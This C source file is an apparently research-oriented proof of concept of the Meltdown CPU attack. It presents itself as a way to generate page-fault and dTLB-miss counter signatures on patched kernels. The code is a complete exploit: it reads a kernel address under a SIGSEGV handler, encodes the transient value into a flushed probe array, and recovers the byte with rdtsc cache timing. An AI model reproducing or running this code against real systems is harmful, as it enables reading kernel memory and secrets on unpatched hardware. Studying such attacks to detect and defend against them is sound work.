/*
 * Meltdown — Kernel Memory Read Attempt (Educational PoC)
 *
 * Meltdown exploits the transient execution window after a page-fault exception:
 *   1. Access a kernel virtual address (causes page fault)
 *   2. CPU transiently executes instructions after the fault
 *   3. The transient read is encoded into cache before the fault is handled
 *
 * On patched kernels (KPTI enabled), this will NOT succeed in reading kernel
 * memory. This PoC instead demonstrates the HPC signature: repeated faulting
 * accesses generate very high dTLB-miss and page-fault counts.
 *
 * For research/educational use only.
 * Compile: gcc -O0 -msse2 -o meltdown meltdown.c
 */

#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <setjmp.h>
#include <x86intrin.h>

#define PROBE_SIZE   (256 * 4096)
#define ITERATIONS   500000

static uint8_t probe_array[PROBE_SIZE];
static sigjmp_buf fault_buf;
static volatile int fault_count = 0;

static inline uint64_t rdtsc_begin(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("mfence\nlfence\nrdtsc\nlfence"
                         : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

static void sigsegv_handler(int sig) {
    (void)sig;
    fault_count++;
    siglongjmp(fault_buf, 1);
}

static void attempt_kernel_read(uintptr_t kernel_addr, uint8_t *leaked) {
    /* Flush probe array */
    for (int i = 0; i < 256; i++)
        _mm_clflush(&probe_array[i * 4096]);
    _mm_mfence();

    if (sigsetjmp(fault_buf, 1) == 0) {
        /* This will fault on patched kernels */
        volatile uint8_t val = *(uint8_t *)kernel_addr;
        /* Transiently encode val into cache state */
        volatile uint8_t dummy = probe_array[val * 4096];
        (void)dummy;
    }
    /* Fault handled — measure which probe page is hot */
    for (int i = 0; i < 256; i++) {
        uint64_t t0 = rdtsc_begin();
        (void)probe_array[i * 4096];
        uint64_t t1 = rdtsc_begin();
        if (t1 - t0 < 80) {
            *leaked = (uint8_t)i;
            return;
        }
    }
    *leaked = 0;
}

int main(int argc, char *argv[]) {
    int iterations = argc > 1 ? atoi(argv[1]) : ITERATIONS;

    struct sigaction sa = { .sa_handler = sigsegv_handler, .sa_flags = SA_NODEFER };
    sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, NULL);

    memset(probe_array, 0, sizeof(probe_array));

    /* Target: a kernel address (will fault on KPTI-patched systems) */
    uintptr_t target_addr = 0xffff800000000000ULL;

    fprintf(stderr, "[meltdown] iterations=%d target_addr=0x%lx\n",
            iterations, target_addr);
    fprintf(stderr, "[meltdown] Note: KPTI-patched kernels will fault every attempt\n");

    uint64_t t0 = rdtsc_begin();
    uint8_t leaked = 0;

    for (int i = 0; i < iterations; i++) {
        attempt_kernel_read(target_addr + i, &leaked);
        if (i % 50000 == 0 && i > 0) {
            fprintf(stderr, "  [%d] faults=%d leaked_byte=0x%02x\n",
                    i, fault_count, leaked);
        }
    }

    uint64_t t1 = rdtsc_begin();
    fprintf(stderr, "RESULT: faults=%d total_cycles=%lu cycles/iter=%.1f\n",
            fault_count, t1 - t0, (double)(t1 - t0) / iterations);
    printf("fault_count=%d\n", fault_count);
    return 0;
}
